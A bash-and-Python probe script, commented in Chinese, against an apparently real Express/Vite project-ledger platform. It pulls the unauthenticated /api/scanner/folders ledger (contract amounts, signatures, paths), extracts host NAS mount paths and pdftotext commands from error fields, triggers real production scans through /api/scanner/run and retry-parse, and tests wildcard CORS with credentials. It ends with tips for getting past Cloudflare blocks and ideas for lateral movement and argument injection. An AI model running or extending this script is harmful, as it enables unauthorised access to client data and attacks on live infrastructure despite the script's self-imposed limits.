#!/usr/bin/env bash
# scanner_controlplane_zeroauth_path_cors_probe.sh
# 自研工程台账/消息管理平台（Express 后端 + Vite SPA 前端）—— /api/scanner/* 控制面
# 零鉴权 + parse_error 宿主机路径/命令泄露 + 全站 CORS 通配，只读定性探测。
#
# 用法:
#   bash scanner_controlplane_zeroauth_path_cors_probe.sh https://<TARGET>
#   bash scanner_controlplane_zeroauth_path_cors_probe.sh https://<TARGET> proxy
#
# 背景（实测结论，换目标只需换 H）:
#   站点常态 /admin 403、/login 200，看起来有防护；但 /api 下的扫描器控制面整族
#   没有鉴权中间件：
#     · GET  /api/scanner/folders                      -> 客户工程目录台账（读面）
#     · POST /api/scanner/run                          -> 真实执行全盘扫描（写侧控制面）
#     · POST /api/scanner/folders/{id}/retry-parse     -> 触发单目录重新解析（写侧）
#   folders 的 parse_error 字段是 Node child_process 的原始报错串，字面包含
#   宿主机绝对挂载路径与外部命令 pdftotext 的完整调用形态，等于直接给出
#   "后端挂了哪个 NAS 卷、用什么二进制解析、产物写回哪里"。
#
# 本脚本只做定性证明：每接口 1 发，不遍历、不批量、不外发。

set -u

H="${1:?usage: bash $0 https://<TARGET> [proxy]}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
O=./scanner_probe; mkdir -p "$O"
C=(curl -sS -k -A "$UA" -H 'Accept: application/json, text/plain, */*')

# 信道：默认直连（本机/平台 mitm 常改写响应 => 502/000/TLS EOF 假阴性）。
# 若目标只在 Cloudflare 后、直连不可达，传 proxy 走环境代理（此时必须串行 >=3s）。
if [ "${2:-}" = "proxy" ]; then
  echo '  [i] 走环境代理信道'
else
  C+=(--noproxy '*')
fi

echo "##### 目标: $H"
echo "##### 输出: $O"
echo

# ===========================================================================
# [0] 假阳性基线（必做）：Express + Vite SPA 会把任何不存在的 /api 路径
#     兜底成首页并返回 200，所以"200"本身不算命中。
# ===========================================================================
echo '== [0] SPA 兜底基线（不存在路径）============================='
RAND="$(date +%s)"
"${C[@]}" -o "$O/base.bin" \
  -w 'base http=%{http_code} type=%{content_type} size=%{size_download}\n' \
  "$H/api/artex_no_such_$RAND"
BASE_SIZE=$(wc -c < "$O/base.bin")
echo "base sha256=$(sha256sum "$O/base.bin" | cut -d' ' -f1) size=$BASE_SIZE"
echo '      ↑ 200+text/html+数百字节 = SPA 回落负样本；同形同大小的 200 一律丢弃'
echo

# ===========================================================================
# [1] 主判据：GET /api/scanner/folders 零凭据直出工程台账
#     实测参照：200 / application/json; charset=utf-8 / 83,128B / 75 条 / 27 字段
# ===========================================================================
echo '== [1] GET /api/scanner/folders（读面）======================='
"${C[@]}" -D "$O/folders.hdr" -o "$O/folders.json" \
  -w 'folders http=%{http_code} type=%{content_type} size=%{size_download}\n' \
  "$H/api/scanner/folders"
head -1 "$O/folders.hdr"; grep -i '^x-powered-by' "$O/folders.hdr" || true

python3 - "$O" <<'PY'
import json, os, sys, collections
p = os.path.join(sys.argv[1], 'folders.json')
try:
    d = json.load(open(p))
except Exception as e:
    print('  ! 非 JSON（大概率 SPA 兜底页）:', e); raise SystemExit
rows = d.get('data') or []
print('  success =', d.get('success'), ' folders_total =', len(rows))
if not rows:
    print('  ! data 为空：接口存在但库空，换目标/换实例再判'); raise SystemExit
print('  field_count =', len(rows[0].keys()))
print('  fields =', ','.join(list(rows[0].keys())))
rd = collections.Counter(str(x.get('root_dir')) for x in rows)
print('  root_dir 分布 =', dict(rd))
amt = [x for x in rows if x.get('contract_amount')]
print('  含 contract_amount =', len(amt), ' 单笔样例 =', amt[0].get('contract_amount') if amt else None)
print('  含 signature =', sum(1 for x in rows if x.get('signature')))
print('  含 folder_path =', sum(1 for x in rows if x.get('folder_path')))
# 阶段快照里的照片计数（结构因目标而异，只做规模判读）
tot = 0
for x in rows:
    ss = x.get('stage_snapshot') or {}
    if isinstance(ss, dict):
        for v in ss.values():
            try: tot += int(v)
            except Exception: pass
print('  stage_snapshot 照片计数合计 =', tot)
PY
echo '      判据: 200 + application/json + data[] 含 folder_path/contract_amount => 读面零鉴权'
echo

# ===========================================================================
# [2] 决定性判据：parse_error 原文泄露宿主机路径与外部命令
#     实测样例（同一响应内，无需额外请求）：
#       "Command failed: pdftotext -layout /mnt/<nas卷>/<root_dir>/<...>/<contract>.pdf
#        /mnt/<nas卷>/<root_dir>/<...>/<contract>.pdf.parse.txt
#        Internal Error: xref num 1 not found but needed, try to reconstruct…"
# ===========================================================================
echo '== [2] parse_error 宿主机路径/命令泄露 ======================='
python3 - "$O" <<'PY'
import json, os, sys, re
p = os.path.join(sys.argv[1], 'folders.json')
d = json.load(open(p)); rows = d.get('data') or []
hits = [x for x in rows if x.get('parse_error')]
print('  parse_error 非空条数 =', len(hits))
pat = re.compile(r'(?P<cmd>[A-Za-z0-9_./-]+)\s+-layout\s+(?P<src>/\S+\.pdf)\s+(?P<out>/\S+\.pdf\.parse\.txt)')
found = False
for x in hits[:5]:
    e = str(x.get('parse_error'))
    print('  --- id=%s ---' % x.get('id'))
    print('  ' + e[:600].replace('\n', '\n  '))
    m = pat.search(e)
    if m:
        found = True
        print('  [HIT] 外部命令 =', m.group('cmd'))
        print('  [HIT] 挂载根   =', '/'.join(m.group('src').split('/')[:3]))
        print('  [HIT] 产物落点 =', m.group('out'), '(与源 PDF 同目录同名 => 该卷可写)')
if found:
    print('  判据: 命中绝对挂载根 + 外部命令 + 写回源目录的 .parse.txt => 宿主机坐标泄露成立')
else:
    print('  ! 未见 pdftotext 形态；仍检查是否含其它绝对路径/命令（同样算泄露）')
PY
echo

# ===========================================================================
# [3] 写侧控制面：POST /api/scanner/run 空 body 即真实执行一次全盘扫描
#     实测：200 / 12.27s / 275B；data.folders=72,inProgress=12,archived=60,matched=30
#           created/renamed/missing/parsed/errors 全空 => 零副作用，可作无害基线
#     注意：本步有真实副作用风险，只发一次；若返回 created/renamed 非空说明改动了生产目录。
# ===========================================================================
echo '== [3] POST /api/scanner/run（写侧，空 body）================='
"${C[@]}" -X POST -H 'Content-Type: application/json' --data-binary '' \
  -o "$O/run.json" \
  -w 'run http=%{http_code} time=%{time_total}s size=%{size_download}\n' \
  "$H/api/scanner/run"
python3 - "$O" <<'PY'
import json, os, sys
p = os.path.join(sys.argv[1], 'run.json')
try: d = json.load(open(p))
except Exception: print('  ! 非 JSON:', open(p).read()[:200]); raise SystemExit
print('  resp =', json.dumps(d, ensure_ascii=False)[:500])
data = d.get('data') or {}
print('  folders/inProgress/archived =', data.get('folders'), data.get('inProgress'), data.get('archived'))
print('  副作用字段 created/renamed/missing/parsed/errors =',
      data.get('created'), data.get('renamed'), data.get('missing'), data.get('parsed'), data.get('errors'))
PY
echo '      判据: 200 且耗时明显 > 静态接口(1-2s)，data 各副作用数组为空 => 真实扫描 + 本次零副作用'
echo

# ===========================================================================
# [4] retry-parse 零鉴权（用 [1] 拿到的第一个 id）
#     实测：400 / 77B「該工程已有 25 條進度，不會重複解析」
#     => 路由已挂载、零鉴权、服务端有幂等保护（未真正解析）
# ===========================================================================
echo '== [4] POST /api/scanner/folders/{id}/retry-parse ============'
FID=$(python3 - "$O" <<'PY'
import json, os, sys
d = json.load(open(os.path.join(sys.argv[1], 'folders.json')))
rows = d.get('data') or []
print(rows[0].get('id') if rows else '')
PY
)
if [ -n "$FID" ]; then
  echo "  folder id = $FID"
  "${C[@]}" -X POST -H 'Content-Type: application/json' --data-binary '' \
    -o "$O/retry.json" \
    -w 'retry http=%{http_code} size=%{size_download}\n' \
    "$H/api/scanner/folders/$FID/retry-parse"
  head -c 300 "$O/retry.json"; echo
  echo '      判据: 400/409 + 业务语义错误（"已有进度/不会重复解析"）=> 进入业务层，零鉴权成立'
else
  echo '  ! 未取到 id，跳过（先确认 [1] 是 JSON）'
fi
echo

# ===========================================================================
# [5] CORS 通配 + 允许凭据 + 全方法（独立第二缺口）
#     实测：204 / ACAO:* / Access-Control-Allow-Credentials: true / 全方法
#     => 任意第三方网页可在访客浏览器内跨域读走 [1] 的全部数据，并跨域触发 [3]
# ===========================================================================
echo '== [5] OPTIONS /api/scanner/run（CORS）======================'
"${C[@]}" -X OPTIONS -D "$O/cors.hdr" -o /dev/null \
  -w 'options http=%{http_code}\n' \
  "$H/api/scanner/run"
grep -iE 'access-control-allow-(origin|credentials|methods)' "$O/cors.hdr" || echo '  ! 未见 CORS 头'
echo '      判据: ACAO:* 且 Allow-Credentials:true => 通配源+凭据并存，CORS 缺口成立'
echo

# ===========================================================================
# [6] 阴性对照（把该子面关掉，避免后续重复投入）
#     · 不存在的 /api 路由 -> 短 JSON 404（不是 849B HTML），说明后端存在但路由未实现
#     · /api/scanner/projects -> 200 但只有 id/name/status，无路径无金额
# ===========================================================================
echo '== [6] 阴性对照 =============================================='
"${C[@]}" -o "$O/neg1.json" -w 'neg_route http=%{http_code} type=%{content_type} size=%{size_download}\n' \
  "$H/api/relay/quality-pack"
head -c 200 "$O/neg1.json"; echo
"${C[@]}" -o "$O/projects.json" -w 'projects http=%{http_code} type=%{content_type} size=%{size_download}\n' \
  "$H/api/scanner/projects"
python3 - "$O" <<'PY'
import json, os, sys
try: d = json.load(open(os.path.join(sys.argv[1], 'projects.json')))
except Exception: raise SystemExit
rows = d.get('data') or []
print('  projects_total =', len(rows), ' first_keys =', list(rows[0].keys())[:10] if rows else [])
PY
echo

# ===========================================================================
# 汇总判定
# ===========================================================================
cat <<'EOT'
== 判定 =====================================================
  1) [0] 有 SPA 兜底负样本，[1] 是 application/json + 数万字节 + 业务字段
     => 命中真实后端路由，不是伪 200
  2) [1] 请求未带任何 Cookie/Authorization 即拿到工程台账
     => 读面零鉴权成立
  3) [2] parse_error 内含绝对挂载根 + 外部命令 + 写回源目录的 .parse.txt
     => 宿主机路径/命令泄露成立，且证明该卷对后端可写
  4) [3] 空 body 200 且耗时 >> 静态接口 => 零鉴权写侧控制面成立
  5) [5] ACAO:* + Allow-Credentials:true => CORS 放大面成立
  6) [6] 为阴性边界：短 JSON 404 表示路由未实现；projects 无路径/金额，勿计入

== 失败时的常见原因 ==
  - 所有路径都 200 + text/html + 与 base 同大小：全是 SPA 兜底，后端不在该 vhost。
    换 Host/SNI、--resolve 钉源站，或从 /admin、/login 页面 JS 里找真实 API base。
  - scanner/folders 404 且是 HTML：该部署无 scanner 模块（前端 bundle 里搜 scanner 再定）。
  - scanner/folders 200 但 data 为空：接口在、库空；换实例或等扫描后再取，别判负。
  - parse_error 全为 null：解析从未失败过；此时只算"台账泄露"，宿主机坐标不成立，
    不要凭猜测写 /mnt 路径。
  - POST /api/scanner/run 返回 401/403：该实例的写侧另挂了鉴权（读面仍可能开放），
    分别定性，不要一刀切。
  - 403 / Cloudflare 1020 / 521：出口风控或源站不可达，换出口重试，不要判成"有鉴权"。
  - 走代理出现 502/000/TLS EOF：信道假阴性，改 --noproxy '*' 或换可达出口。

== 后续用法（本条的延伸价值） ==
  · 宿主机坐标：parse_error 给出的挂载根 = 该后端可读可写的 NAS 卷，
    可直接作为内网/主机横向的起点（同运营方其它子域、DSM 面板、挂载点枚举）。
  · 外部命令面：run/retry-parse 可被匿名任意频率驱动 -> 后端会遍历该卷并对 PDF
    调 pdftotext -layout <in> <in>.parse.txt。若目录/文件名存在用户可控入口
    （上传、同步、重命名），即具备 argument injection / 写入点的前置条件；
    此为可行性判断，本条未取得可执行证据，勿直接写成 RCE。
  · CORS：ACAO:* + ACAC:true 下，任何网页都能在访客浏览器里静默读取台账并触发 run，
    影响从"需主动发请求"放大为"被动触发"。

== 复现红线 ==
  只读 GET 优先；run / retry-parse 各最多 1 发（会真扫盘）；不并发，串行 >=3s；
  不做口令尝试、不批量枚举 id、不调 send/ask/analyze 类会外发或计费的接口。
EOT